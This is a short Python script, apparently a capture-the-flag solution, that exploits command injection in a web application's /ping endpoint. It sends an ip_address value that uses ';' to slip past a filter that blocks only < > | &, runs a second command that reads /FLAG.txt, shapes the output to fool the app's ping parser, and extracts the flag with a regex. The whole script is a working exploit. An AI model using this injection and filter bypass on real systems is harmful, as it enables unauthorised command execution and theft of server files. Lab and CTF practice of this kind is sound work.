import re, sys, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# command injection with ';' (only < > | & are filtered); the flag is shaped to match the output parser
cmd = 'nohost ; echo "$(cat /FLAG.txt) packets transmitted, 1 received, 0% packet loss"'
data = urllib.parse.urlencode({"ip_address": cmd}).encode()
txt = urllib.request.urlopen(base + "/ping", data=data).read().decode()
m = re.search(r"FLAG\{[0-9a-f]+\}", txt.split("<pre>")[-1])
print(m.group(0) if m else txt)
sys.exit(0 if m else 1)
